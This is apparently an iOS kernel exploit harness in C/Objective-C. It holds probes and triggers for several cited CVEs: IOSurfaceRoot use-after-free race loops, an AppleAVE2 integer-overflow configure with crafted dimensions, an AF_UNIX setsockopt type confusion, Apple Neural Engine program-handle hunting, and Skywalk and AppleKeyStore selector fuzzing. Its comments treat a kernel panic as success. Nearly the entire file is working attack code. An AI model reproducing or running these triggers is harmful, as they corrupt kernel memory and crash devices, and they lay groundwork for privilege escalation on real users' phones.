                typedef int32_t (*gp_t)(void *, void **);
                uint64_t cnf = 0, cin_n = 0, cout_n = 0;
                const char *cinm[8] = {0}, *coutm[8] = {0};
                int32_t rc2 = ((gn_t)sym[1])(clib, &cnf);
                sum_line("e5rt: cnumFunctions rc=%#x n=%llu", rc2, cnf);
                rc2 = ((rfn_t)sym[3])(clib, "main", &cfunc);
                sum_line("e5rt: cretainFunc rc=%#x func=%p", rc2, cfunc);
                if (rc2 == 0 && cfunc) {
                    rc2 = ((oc_t)s2[0])(&copts, cfunc);
                    if (rc2 == 0 && copts) {
                        if (s2[1]) ((sn_t)s2[1])(copts, "main");
                        if (s2[2]) ((ab_t)s2[2])(copts, 1);
                        rc2 = ((oc_t)s2[3])(&cop_, copts);
                        sum_line("e5rt: copCreate rc=%#x op=%p", rc2, cop_);
                    }
                }
                if (cop_) {
                    if (s2[13]) ((gn_t)s2[13])(cfunc, &cin_n);
                    if (s2[14]) ((gn_t)s2[14])(cfunc, &cout_n);
                    sum_line("e5rt: cexterns in=%llu out=%llu",
                             (unsigned long long)cin_n,
                             (unsigned long long)cout_n);
                    if (s2[15] && cin_n)
                        ((en_t)s2[15])(cfunc, cin_n, cinm);
                    if (s2[16] && cout_n)
                        ((en_t)s2[16])(cfunc, cout_n, coutm);
                    int cih = 0, coh = 0;
                    for (uint64_t i = 0; i < cin_n && i < 8; i++)
                        if (cinm[i] &&
                            ((rp_t)s2[4])(cop_, cinm[i], &cin[cih]) == 0 &&
                            cin[cih]) {
                            sum_line("e5rt: cinput '%s'=%p",
                                     cinm[i], cin[cih]); cih++; }
                    for (uint64_t i = 0; i < cout_n && i < 8; i++)
                        if (coutm[i] &&
                            ((rp_t)s2[5])(cop_, coutm[i], &cout[coh]) == 0 &&
                            cout[coh]) {
                            sum_line("e5rt: coutput '%s'=%p",
                                     coutm[i], cout[coh]); coh++; }
                    static const uint64_t cszs[] = {
                        0x100,0x400,0x1000,0x4000,0x10000,0x40000,0x100000,
                        0x400000,0x1000000 };
                    void *cib[8] = {0}, *cob[8] = {0};
                    for (int i = 0; i < cih; i++) {
                        int bd = 0;
                        for (unsigned s = 0; s < 9 && !bd; s++) {
                            if (((ba_t)s2[10])(&cib[i], cszs[s], 0) != 0 ||
                                !cib[i]) continue;
                            if (((bb_t)s2[12])(cin[i], cib[i]) == 0) { bd = 1;
                                sum_line("e5rt: cin[%d] BIND OK sz=%#llx", i,
                                         (unsigned long long)cszs[s]); }
                        }
                        if (!bd) sum_line("e5rt: cin[%d] bind fail", i);
                    }
                    for (int i = 0; i < coh; i++) {
                        int bd = 0;
                        for (unsigned s = 0; s < 9 && !bd; s++) {
                            if (((ba_t)s2[10])(&cob[i], cszs[s], 0) != 0 ||
                                !cob[i]) continue;
                            if (((bb_t)s2[12])(cout[i], cob[i]) == 0) { bd = 1;
                                sum_line("e5rt: cout[%d] BIND OK sz=%#llx", i,
                                         (unsigned long long)cszs[s]); }
                        }
                        if (!bd) sum_line("e5rt: cout[%d] bind fail", i);
                    }
                    if (((int32_t (*)(void *, void *))s2[7])(&cstream, NULL)
                        == 0 && cstream) {
                        if (s2[6]) ((se_t)s2[6])(cop_);
                        int32_t erc = ((ee_t)s2[8])(cstream, cop_);
                        sum_line("e5rt: cencode rc=%#x", erc);
                        erc = ((se_t)s2[9])(cstream);
                        sum_line("e5rt: cexecuteSync rc=%#x", erc);
                        if (erc == 0) for (int i = 0; i < coh; i++) {
                            void *dp = NULL;
                            if (cob[i] && s2[11] &&
                                ((gp_t)s2[11])(cob[i], &dp) == 0 && dp) {
                                char hx[200]; int ho = 0;
                                uint8_t *bp = (uint8_t *)dp;
                                for (int j = 0; j < 64 && ho < 190; j++)
                                    ho += snprintf(hx + ho, sizeof(hx) - ho,
                                                   "%02x", bp[j]);
                                sum_line("e5rt: cout[%d] data=%s", i, hx);
                            }
                        }
                    } else sum_line("e5rt: cstreamCreate fail");
                }
            }
        } else {
            sum_line("e5rt: compiler syms missing, skip MIL compile");
        }
    }
    // ===== ANEC path: feed the E5 bundle to _ANEModel/_ANEClient =====
    // e5rt loads the bundle fine; ANEC may map it to a kernel
    // programHandle usable by H11ANEInDirectPathClient (CVE-2026-43748).
    {
        void *ane_fw2 = dlopen("/System/Library/PrivateFrameworks/"
                               "AppleNeuralEngine.framework/AppleNeuralEngine",
                               RTLD_NOW);
        Class AC2 = NSClassFromString(@"_ANEClient");
        Class AM2 = NSClassFromString(@"_ANEModel");
        sum_line("e5rt: anec fw=%p AC=%p AM=%p", ane_fw2, AC2, AM2);
        if (ane_fw2 && AC2 && AM2) {
            id anec2 = [AC2 performSelector:@selector(sharedConnection)];
            sum_line("e5rt: anec2=%p", anec2);
            NSString *cands_e5[] = {
                @"/System/Library/ImagingNetworks/personsemantics-preview.H11.E5.espresso.bundle",
                @"/System/Library/ImagingNetworks/personsemantics-u8-v3.H11.E5.espresso.bundle",
                @"/System/Library/ImagingNetworks/smartcam_5_2_0.H11.E5.espresso.bundle",
                nil };
            NSString *docd = [NSSearchPathForDirectoriesInDomains(
                NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
            NSString *local_bundle = docd ? [docd
                stringByAppendingPathComponent:@"pv.H11.E5.espresso.bundle"] : nil;
            for (int ci = -1; ci < 3; ci++) {
                NSString *base = ci < 0 ? local_bundle : cands_e5[ci];
                if (!base) continue;
                NSArray *paths = @[ base,
                    [base stringByAppendingPathComponent:@"H11.bundle"],
                    [base stringByAppendingPathComponent:@"H11.bundle/H11.e5"],
                    [base stringByAppendingPathComponent:@"H11.bundle/main/segment_0__ane/net.hwx"] ];
                for (NSUInteger pi = 0; pi < paths.count; pi++) {
                    NSString *p = paths[pi];
                    BOOL isDir = [[NSFileManager defaultManager]
                        fileExistsAtPath:p isDirectory:&(BOOL){YES}];
                    NSURL *u = [NSURL fileURLWithPath:p isDirectory:isDir];
                    NSString *key = [NSString stringWithFormat:@"e5probe/%d/%lu",
                                     ci, (unsigned long)pi];
                    for (int mt = 0; mt < 2; mt++) {
                        NSDictionary *o = @{
                            @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
                            @"kANEFModelType": mt ? @"kANEFModelPreCompiled"
                                                 : @"kANEFModelMIL",
                        };
                        id md = ((id (*)(id,SEL,id,id,id,id))objc_msgSend)(
                            AM2, @selector(modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:),
                            u, u, key, nil);
                        if (!md) { sum_line("e5rt: anec md nil %s mt%d", p.UTF8String, mt); continue; }
                        NSError *er = nil;
                        BOOL ok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
                            anec2, @selector(doLoadModel:options:qos:error:), md, o, 2, &er);
                        unsigned long long ph = 0;
                        @try { ph = ((unsigned long long (*)(id,SEL))objc_msgSend)(
                                  md, @selector(programHandle)); } @catch (...) {}
                        sum_line("e5rt: anec %s mt%d ok=%d handle=%#llx err=%s",
                                 p.UTF8String, mt, ok, ph, nserr_str(er));
                        if (ph) sum_line("e5rt: *** PROGRAMHANDLE %#llx ***", ph);
                    }
                }
            }
        }
    }
out:
#undef sum_line
}

// ===== CVE-2026-28819: Skywalk/AppleBCM packet_copy OOB write =====
// Recon + selector sweep on IOSkywalkInterface / AppleBCMWLAN user clients.
// The real trigger needs a crafted mbuf/pkt; first find what selectors
// actually exist and which survive a call. May panic - keep after ANE.
static void skywalk_probe(void)
{
    log_line("[i] skywalk: CVE-2026-28819 IOSkywalk/BCM recon start\n");
    static const char *svcs[] = {
        "IOSkywalkInterface", "IOSkywalkFamily", "IOSkywalkPacketPool",
        "AppleBCMWLANBusInterfacePCIe", "AppleBCMWLAN", "IO80211Interface"
    };
    int opened = 0;
    for (int s = 0; s < 6; s++) {
        io_iterator_t it = IO_OBJECT_NULL;
        if (IOServiceGetMatchingServices(kIOMainPortDefault,
                IOServiceMatching(svcs[s]), &it) != KERN_SUCCESS) continue;
        io_object_t e;
        while ((e = IOIteratorNext(it)) != IO_OBJECT_NULL) {
            char ename[128] = "?";
            IORegistryEntryGetName(e, ename);
            io_connect_t c = MACH_PORT_NULL;
            kern_return_t kr = IOServiceOpen(e, mach_task_self(), 0, &c);
            if (kr != KERN_SUCCESS) {
                sum_line("skywalk: %s %s open kr=0x%x", svcs[s], ename, kr);
                IOObjectRelease(e);
                continue;
            }
            opened++;
            sum_line("skywalk: %s %s OPEN conn=0x%x", svcs[s], ename, c);
            // selector census: scalar-in probe, 0 args then 4 args
            for (uint32_t sel = 0; sel <= 0x40; sel++) {
                uint64_t in[4] = { 0, 0, 0, 0 };
                uint64_t out[4] = { 0 };
                uint32_t oc = 8;
                kern_return_t r = IOConnectCallMethod(c, sel,
                    in, 0, NULL, 0, out, &oc, NULL, NULL);
                if (r != kIOReturnBadArgument && r != kIOReturnUnsupported
                    && r != kIOReturnError && r != kIOReturnNoDevice) {
                    sum_line("skywalk: sel=0x%x noargs kr=0x%x oc=%u", sel, r, oc);
                }
            }
            for (uint32_t sel = 0; sel <= 0x40; sel++) {
                uint64_t in[4] = { 0x10, 0, 0, 0 };
                uint64_t out[4] = { 0 };
                uint32_t oc = 8;
                kern_return_t r = IOConnectCallMethod(c, sel,
                    in, 4, NULL, 0, out, &oc, NULL, NULL);
                if (r != kIOReturnBadArgument && r != kIOReturnUnsupported
                    && r != kIOReturnError && r != kIOReturnNoDevice) {
                    sum_line("skywalk: sel=0x%x args kr=0x%x oc=%u", sel, r, oc);
                }
            }
            IOServiceClose(c);
            IOObjectRelease(e);
        }
        IOObjectRelease(it);
    }
    sum_line("skywalk: opened=%d - done", opened);
    log_line("[i] skywalk: done opened=%d\n", opened);
}

// ===== CVE-2026-28972 (alt): SO_STATISTICS_EVENT type confusion =====
// sosetopt() calls nstat_pcb_event(sotoinpcb(so)) with no domain check;
// on AF_UNIX so_pcb is unpcb (200B) but inpcb.nstat_locus is at +0x230,
// so the TAILQ walk derefs a pointer read past the allocation.
// Confirmed panic on iOS 26.3.1 A19; unknown on 18.7.8 - worth one shot.
static void so_stat_probe(void)
{
    log_line("[i] sostat: SO_STATISTICS_EVENT type confusion probe start\n");
    int sv[2] = { -1, -1 };
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
        sum_line("sostat: socketpair errno=%d", errno);
        return;
    }
    int64_t ev = 1; /* SO_STATISTICS_EVENT_ENTER_CELLFALLBACK */
    int r = setsockopt(sv[0], SOL_SOCKET, 0x1123, &ev, sizeof(ev));
    sum_line("sostat: setsockopt rc=%d errno=%d - PANIC=hit", r, errno);
    log_line("[i] sostat: done rc=%d errno=%d\n", r, errno);
    close(sv[0]); close(sv[1]);
}

// ===== CVE-2026-112477: IOSurfaceRootUserClient registry UAF =====
// sel17 (async register) inserts a node holding surface->owner; if the
// surface is freed while the node stays, registry walks deref stale owner.
// Fixed only in iOS 26.7.2/27.2 - likely UNPATCHED on entire 18.x line.
// Ported from sparticle62ops/israce-probe (Kimi-2011 research notes).
// Calib first: sync sel17 must fail, async must succeed; else skip.
#define IOSF_SEL_REG 17
#define IOSF_SEL_DEREG 18

static IOSurfaceRef iosf_mk_surface(void)
{
    int w = 64, h = 4, bpe = 4, pf = 0x42475241; /* 'BGRA' */
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    const void *vk[4] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"),
                          CFSTR("IOSurfacePixelFormat") };
    const void *vv[4] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef s = IOSurfaceCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return s;
}

static kern_return_t iosf_reg_async(io_connect_t c, mach_port_t wp)
{
    uint64_t in[3] = { 1, 2, 3 };
    uint64_t ref = 0x1122334455667788ull;
    uint32_t soc = 0;
    return IOConnectCallAsyncMethod(c, IOSF_SEL_REG, wp, &ref, 1,
                                    NULL, 0, in, 24, NULL, &soc, NULL, NULL);
}

static kern_return_t iosf_reg_sync(io_connect_t c)
{
    uint64_t in[3] = { 1, 2, 3 };
    return IOConnectCallMethod(c, IOSF_SEL_REG, NULL, 0, in, 24,
                               NULL, NULL, NULL, NULL);
}

static volatile int iosf_run;
static volatile uint64_t iosf_ops;
static void *iosf_spam_lock(void *arg)
{
    IOSurfaceRef s = (IOSurfaceRef)arg;
    uint32_t seed = 0;
    while (iosf_run) {
        IOSurfaceLock(s, 0, &seed);
        IOSurfaceUnlock(s, 0, &seed);
        __sync_fetch_and_add(&iosf_ops, 1);
    }
    return NULL;
}

static void iosf_uaf_probe(void)
{
    log_line("[i] iosf: CVE-2026-112477 IOSurfaceRoot registry UAF start\n");
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                 IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { sum_line("iosf: IOSurfaceRoot not found"); return; }
    io_connect_t c = MACH_PORT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &c);
    if (kr != KERN_SUCCESS || c == MACH_PORT_NULL) {
        sum_line("iosf: open kr=0x%x", kr);
        IOObjectRelease(svc);
        return;
    }

    // calibrate: sync must fail (async-only method), async must succeed
    mach_port_t wp = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wp);
    uint32_t rs = (uint32_t)iosf_reg_sync(c);
    uint32_t ra = (uint32_t)iosf_reg_async(c, wp);
    printf("[i] iosf: calib sync=0x%x async=0x%x\n", rs, ra);
    sum_line("iosf: calib sync=0x%x async=0x%x", rs, ra);
    if (ra != KERN_SUCCESS) {
        sum_line("iosf: sel17 async unsupported on this build - dead end");
        IOServiceClose(c);
        mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
        IOObjectRelease(svc);
        return;
    }
    IOServiceClose(c);
    mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);

    // lockdeg loop: register -> surface + lock/unlock threads -> close ->
    // release. Published hit was iter ~100; run 300.
    int done = 0;
    for (int it = 0; it < 300; it++) {
        io_connect_t cc = MACH_PORT_NULL;
        if (IOServiceOpen(svc, mach_task_self(), 0, &cc)
            != KERN_SUCCESS) break;
        mach_port_t w = MACH_PORT_NULL;
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &w);
        if (iosf_reg_async(cc, w) != KERN_SUCCESS) {
            IOServiceClose(cc);
            mach_port_mod_refs(mach_task_self(), w, MACH_PORT_RIGHT_RECEIVE, -1);
            continue;
        }
        IOSurfaceRef s = iosf_mk_surface();
        if (!s) { IOServiceClose(cc); continue; }
        iosf_run = 1; iosf_ops = 0;
        pthread_t th[6];
        for (int i = 0; i < 4; i++) pthread_create(&th[i], NULL, iosf_spam_lock, s);
        usleep(100 + (it % 60) * 30);
        IOServiceClose(cc);       // free point
        usleep(300);
        iosf_run = 0;
        for (int i = 0; i < 4; i++) pthread_join(th[i], NULL);
        CFRelease(s);              // walk point
        mach_port_mod_refs(mach_task_self(), w, MACH_PORT_RIGHT_RECEIVE, -1);
        done++;
        if ((it % 50) == 49)
            printf("[i] iosf: it=%d done=%d ops=%llu\n", it + 1, done,
                   (unsigned long long)iosf_ops);
    }
    printf("[i] iosf: done iters=%d - PANIC=hit\n", done);
    sum_line("iosf: registry UAF done iters=%d - PANIC=hit", done);

    // phase 2 (duper-cves §4): pending-list teardown race. sel17 async
    // enqueues a pending item on the uc; IOServiceClose teardown unlinks
    // the list. On 27.0-style builds an insert landing after the unlink
    // pass dangles off the freed uc. Hammer close mid-storm.
    static volatile int iosf2_stop;
    static volatile io_connect_t iosf2_conn;
    static volatile unsigned long iosf2_calls, iosf2_closes;
    iosf2_stop = 0; iosf2_calls = iosf2_closes = 0;

    for (int it = 0; it < 400 && !iosf2_stop; it++) {
        io_connect_t cc = MACH_PORT_NULL;
        if (IOServiceOpen(svc, mach_task_self(), 0, &cc)
            != KERN_SUCCESS) break;
        mach_port_t w = MACH_PORT_NULL;
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &w);
        iosf2_conn = cc;
        // storm thread: async sel17 enqueue loop on this conn
        // (runs on a detached pthread; conn closed underneath it)
        // implement inline via a tiny block thread
        __block int stop = 0;
        __block unsigned long calls = 0;
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            while (!stop) {
                io_connect_t c = iosf2_conn;
                if (c != MACH_PORT_NULL) {
                    iosf_reg_async(c, w);
                    __sync_fetch_and_add(&calls, 1);
                }
            }
        });
        usleep(50 + (it % 40) * 25);   // let storm build
        IOServiceClose(cc);           // teardown mid-flight
        __sync_fetch_and_add(&iosf2_closes, 1);
        iosf2_calls += calls;
        stop = 1;
        usleep(200);                   // let stragglers drain
        mach_port_mod_refs(mach_task_self(), w, MACH_PORT_RIGHT_RECEIVE, -1);
        if ((it % 80) == 79)
            sum_line("iosf2: it=%d calls=%lu closes=%lu", it + 1,
                     iosf2_calls, iosf2_closes);
    }
    iosf2_stop = 1;
    usleep(300000);
    sum_line("iosf2: close-race done calls=%lu closes=%lu - PANIC=hit",
             iosf2_calls, iosf2_closes);
    IOObjectRelease(svc);
}

// ===== ANE user-client recon =====
// CVE-2026-84494/112696/28928 live in ANE paths beyond the MIL model
// route. Census showed H11ANEIn type1 OPEN, others e00002c7; check every
// plausible ANE service x type 0..15 for any openable user client
// (e.g. DirectPath interfaces used by the other CVEs).
static void ane_recon_probe(void)
{
    log_line("[i] anerecon: ANE user-client census start\n");
    const char *pats[] = { "H11ANEIn", "AppleH11ANE", "ANE", "AppleAVD" };
    int opened = 0;
    for (unsigned p = 0; p < sizeof(pats)/sizeof(pats[0]); p++) {
        io_iterator_t it = IO_OBJECT_NULL;
        if (IOServiceGetMatchingServices(kIOMainPortDefault,
                IOServiceMatching((char *)pats[p]), &it) != KERN_SUCCESS)
            continue;
        io_object_t e;
        int n = 0;
        while ((e = IOIteratorNext(it)) != IO_OBJECT_NULL && n < 8) {
            n++;
            char name[128] = "?";
            IORegistryEntryGetName(e, name);
            for (uint32_t t = 0; t <= 15; t++) {
                io_connect_t c = MACH_PORT_NULL;
                kern_return_t kr = IOServiceOpen(e, mach_task_self(), t, &c);
                if (kr == KERN_SUCCESS && c != MACH_PORT_NULL) {
                    printf("[i] anerecon: OPEN %s type=%u conn=0x%x\n",
                           name, t, (unsigned)c);
                    sum_line("anerecon: OPEN %s type=%u", name, t);
                    opened++;
                    IOServiceClose(c);
                }
            }
            IOObjectRelease(e);
        }
        IOObjectRelease(it);
    }
    printf("[i] anerecon: done opened=%d\n", opened);
    sum_line("anerecon: done opened=%d", opened);
    log_line("[i] anerecon: done\n");
}

// ===== CVE-2026-64747 AppleAVE2UserClient direct IOKit probe =====
// Wire format RE'd from macOS kext 905.40.1 (github.com/eddinos2/CVE-2026-64747).
// iOS 18.7.8 kext = 803.73.1 (from kernelcache Info.plist). Selector table may
// differ on iOS - we probe shapes first, then fire create+configure.
// Overflow: 32-bit LRB work-buffer calc wraps at w=64656 h=8080 in the
// HEVC-10bit-multipass (mode-5) path -> undersized DART buffer.
#define AVE2_SEL_CREATE     1u
#define AVE2_SEL_CONFIGURE  4u
#define AVE2_CREATE_IN      0x920u
#define AVE2_CREATE_OUT     0x28u
#define AVE2_CFG_IN         0x1a0a0u
#define AVE2_CFG_OUT        0x20u
#define AVE2_OFF_VERSION    0x28u    // char[15] kext version
#define AVE2_OFF_LOGIDX     0x808u   // u64 monotonic
#define AVE2_OFF_LOGLEVEL   0x910u   // s32 >= 1
#define AVE2_OFF_LOGCOUNT   0x914u   // s32 > 0
#define AVE2_OFF_ENCTYPE    0x918u   // s32 = 1 (HEVC)
#define AVE2_OFF_DATACNT    0x10u    // s64 >= 0
#define AVE2_OFF_PRIORITY   0x350u   // s32, (p+100)<0x12d
#define AVE2_OFF_WIDTH      0xd90u   // s32
#define AVE2_OFF_HEIGHT     0xd94u   // s32
#define AVE2_OFF_SLICES     0x2ffcu   // (slices-1)<0x20
#define AVE2_OFF_P6         0x2f64u  // chroma = 2 (4:2:0)
#define AVE2_OFF_P8         0x2f68u  // bit depth = 10
#define AVE2_OFF_P9FLAG     0x2f74u  // byte bit0 = 0
#define AVE2_OFF_ENC_ECHO   0x3204u  // == session encType = 1
#define AVE2_OFF_NUMLAYERS  0x312cu  // in {1,2}
#define AVE2_OFF_NUMVIEWS   0x3130u  // in {1,2}
#define AVE2_OFF_SUBLAYERS  0x5a0u   // < 9
#define AVE2_OFF_CHROMAFMT  0x6860u  // HEVC chroma fmt u32

static void wr32(uint8_t *b, size_t off, uint32_t v)
{ memcpy(b + off, &v, 4); }
static void wr64(uint8_t *b, size_t off, uint64_t v)
{ memcpy(b + off, &v, 8); }

typedef struct {
    io_connect_t conn;
    uint8_t *in;
    mach_port_t wake;
    uint64_t ref[4];
    kern_return_t kr;
    unsigned char out[0x20];
    size_t outsz;
} ave2_async_t;

static void *ave2_async_thr(void *arg)
{
    ave2_async_t *a = (ave2_async_t *)arg;
    a->kr = IOConnectCallAsyncStructMethod(a->conn, AVE2_SEL_CONFIGURE,
                                          a->wake, a->ref, 4,
                                          a->in, AVE2_CFG_IN,
                                          a->out, &a->outsz);
    return NULL;
}

static void ave2uc_probe(void)
{
    printf("[i] ave2uc: CVE-2026-64747 IOKit probe start\n");
    io_service_t svc = iosvc_find("AppleAVE2Driver");
    if (!svc) svc = iosvc_find("AppleAVE2");
    if (!svc) { printf("[i] ave2uc: no AppleAVE2 service\n");
                sum_line("ave2uc: service not found"); return; }
    io_connect_t conn = 0;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
    printf("[i] ave2uc: open type=1 kr=0x%x conn=%u\n", okr, conn);
    if (okr != KERN_SUCCESS || !conn) {
        sum_line("ave2uc: open failed kr=0x%x", okr); return; }

    // shape probe: sels 1..10, in sizes from macOS table
    static const uint32_t insz[] = {0x920,0x28,0x38,0x1a0a0,0x1a0b0,
                                    0x30,0x30,0x30,0x30,0x30};
    static const uint32_t outsz[] = {0x28,0x20,0x20,0x20,0x150,
                                     0x20,0x20,0x20,0x20,0x20};
    for (uint32_t s = 1; s <= 10; s++) {
        uint8_t *bin = calloc(1, insz[s-1]);
        uint8_t bout[0x150]; size_t bosz = outsz[s-1];
        kern_return_t kr = IOConnectCallStructMethod(conn, s, bin, insz[s-1],
                                                    bout, &bosz);
        printf("[i] ave2uc: sel%u in=0x%x out=0x%zx kr=0x%x\n",
               s, insz[s-1], bosz, kr);
        free(bin);
    }

    // session create (sel1)
    uint8_t cin[AVE2_CREATE_IN]; memset(cin, 0, sizeof(cin));
    memcpy(cin + AVE2_OFF_VERSION, "803.73.1", 8);   // iOS kext version
    wr64(cin, AVE2_OFF_LOGIDX, 0x1000);
    wr32(cin, AVE2_OFF_LOGLEVEL, 1);
    wr32(cin, AVE2_OFF_LOGCOUNT, 1);
    wr32(cin, AVE2_OFF_ENCTYPE, 1);
    uint8_t cout[AVE2_CREATE_OUT]; size_t cosz = sizeof(cout);
    kern_return_t ckr = IOConnectCallStructMethod(conn, AVE2_SEL_CREATE,
                                                 cin, sizeof(cin), cout, &cosz);
    uint64_t cookie = 0; uint32_t cstatus = 0xffffffff;
    if (cosz >= 0x20) {
        memcpy(&cookie, cout, 8);
        memcpy(&cstatus, cout + 0x18, 4);
    }
    printf("[i] ave2uc: create kr=0x%x st=0x%x cookie=0x%llx\n",
           ckr, cstatus, (unsigned long long)cookie);
    sum_line("ave2uc: create kr=0x%x st=0x%x cookie=0x%llx",
             ckr, cstatus, (unsigned long long)cookie);
    if (ckr != KERN_SUCCESS || cstatus != 0) {
        printf("[i] ave2uc: create rejected - trying configure anyway\n");
    }

    // configure (sel4) - try sync first, then async (macOS gate wants async)
    uint8_t *cfg = calloc(1, AVE2_CFG_IN);
    wr64(cfg, AVE2_OFF_DATACNT, 0);
    wr32(cfg, AVE2_OFF_PRIORITY, 0);
    wr32(cfg, AVE2_OFF_WIDTH, 64656);
    wr32(cfg, AVE2_OFF_HEIGHT, 8080);
    wr32(cfg, AVE2_OFF_SLICES, 1);
    wr32(cfg, AVE2_OFF_P6, 2);
    wr32(cfg, AVE2_OFF_P8, 10);
    wr32(cfg, AVE2_OFF_ENC_ECHO, 1);
    wr32(cfg, AVE2_OFF_NUMLAYERS, 1);
    wr32(cfg, AVE2_OFF_NUMVIEWS, 1);
    wr32(cfg, AVE2_OFF_SUBLAYERS, 0);
    wr32(cfg, AVE2_OFF_CHROMAFMT, 0);

    uint8_t o4[AVE2_CFG_OUT]; size_t o4sz = sizeof(o4);
    kern_return_t k4 = IOConnectCallStructMethod(conn, AVE2_SEL_CONFIGURE,
                                               cfg, AVE2_CFG_IN, o4, &o4sz);
    printf("[i] ave2uc: cfg sync kr=0x%x\n", k4);
    sum_line("ave2uc: cfg sync kr=0x%x", k4);

    if (k4 == 0xe00002bc || k4 == kIOReturnBadArgument || k4 == kIOReturnUnsupported) {
        // async path: needs a wake port
        mach_port_t wake = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake) == KERN_SUCCESS) {
            ave2_async_t a; memset(&a, 0, sizeof(a));
            a.conn = conn; a.in = cfg; a.wake = wake;
            a.outsz = sizeof(a.out);
            pthread_t th;
            pthread_create(&th, NULL, ave2_async_thr, &a);
            pthread_detach(th);
            usleep(3000000);   // give kernel 3s to chew the configure
            printf("[i] ave2uc: async submit kr=0x%x (waiting)\n", a.kr);
            sum_line("ave2uc: cfg async submit kr=0x%x", a.kr);
            // IOConnectComplete would block; kernel panic is the success signal
            usleep(2000000);
            mach_port_deallocate(mach_task_self(), wake);
        }
    }

    // variant: smaller dims that still stress 32-bit math, sync
    wr32(cfg, AVE2_OFF_WIDTH, 8192);
    wr32(cfg, AVE2_OFF_HEIGHT, 8192);
    memset(o4, 0, sizeof(o4)); o4sz = sizeof(o4);
    k4 = IOConnectCallStructMethod(conn, AVE2_SEL_CONFIGURE,
                                 cfg, AVE2_CFG_IN, o4, &o4sz);
    printf("[i] ave2uc: cfg 8192x8192 sync kr=0x%x\n", k4);
    sum_line("ave2uc: cfg 8192x8192 kr=0x%x", k4);

    free(cfg);
    IOServiceClose(conn);
    IOObjectRelease(svc);
    sum_line("ave2uc: done - kernel alive");
}

// ===== AppleKeyStore selector fuzz =====
// census: all 8 types OPEN; sel0/sel1 return kr=0 on zeroed 128B struct.
// Not gated - driver parses input. Fuzz struct sizes + scalar combos,
// log anything that isn't the standard gate codes.
static void keystore_probe(void)
{
    printf("[i] keystore: AppleKeyStore selmap+fuzz start\n");
    io_service_t svc = iosvc_find("AppleKeyStore");
    if (!svc) { printf("[i] keystore: service not found\n"); return; }
    int live = 0;
    for (uint32_t t = 0; t < 8; t++) {
        io_connect_t c = 0;
        if (IOServiceOpen(svc, mach_task_self(), t, &c) != KERN_SUCCESS || !c)
            continue;
        // struct method sel0/sel1 with varying input sizes
        static const size_t szs[] = {0,4,8,16,32,64,128,256};
        for (uint32_t sel = 0; sel <= 3; sel++) {
            for (unsigned si = 0; si < sizeof(szs)/sizeof(szs[0]); si++) {
                uint8_t in[256]; memset(in, 0, sizeof(in));
                // sprinkle plausible-looking fields: len prefixes + nonzero tail
                if (szs[si] >= 8) {
                    *(uint32_t*)in = (uint32_t)szs[si];
                    memset(in + 4, 0x41, szs[si] > 4 ? szs[si] - 4 > 32 ? 32 : szs[si]-4 : 0);
                }
                uint8_t out[512]; size_t osz = sizeof(out);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, in, szs[si], out, &osz);
                if (kr != 0xe00002c2 && kr != 0xe00002bc && kr != 0xe00002c7 &&
                    kr != 0xe00002c9 && kr != 0xe00002e2) {
                    printf("[i] keystore: t%u sel%u struct sz=%zu kr=%#x osz=%lu\n",
                           t, sel, szs[si], kr, (unsigned long)osz);
                    live++;
                }
            }
            // scalar method sel0..3
            uint64_t sc[4] = {0,1,0x1000,0xffffffff};
            uint64_t so[8] = {0}; size_t ssz = sizeof(so);
            kern_return_t sk = IOConnectCallScalarMethod(c, sel, sc, 4, so, &ssz);
            if (sk != 0xe00002c2 && sk != 0xe00002bc && sk != 0xe00002c7 &&
                sk != 0xe00002c9 && sk != 0xe00002e2) {
                printf("[i] keystore: t%u sel%u scalar kr=%#x so0=%llu\n",
                       t, sel, sk, (unsigned long long)so[0]);
                live++;
            }
        }
        IOServiceClose(c);
        usleep(2000);
    }
    IOObjectRelease(svc);
    printf("[i] keystore: done live=%d\n", live);
    sum_line("keystore: done live=%d", live);
}

// ===== CVE-2026-43748 H11ANEInDirectPathClient prewire heap overflow =====
// ANE_ProgramCheckandPrewireBuffers_gated allocs a 0x820B buffer for
// ANEProgramPrewireMemoryMapRequest but the descriptor loop accepts up to
// 0xff buffers (kANEMaxBuffers) while the entry table only holds 0x80
// x 0x10B records -> up to ~0x7f0B OOB kernel heap write (kalloc.3072).
// Public iOS PoC: vschko/CaseStudies/CVE-2026-43748 - 254-input MIL model
// compiled via private AppleNeuralEngine.framework, then
// doEvaluateDirectWithModel triggers the prewire path. H11ANEIn type=1
// opens with no entitlement on iOS 18.7.8 (R8 census).
#define ANE_IN_COUNT    254u
#define ANE_IN_SURF     602112u
#define ANE_OUT_SURF    0x4000u
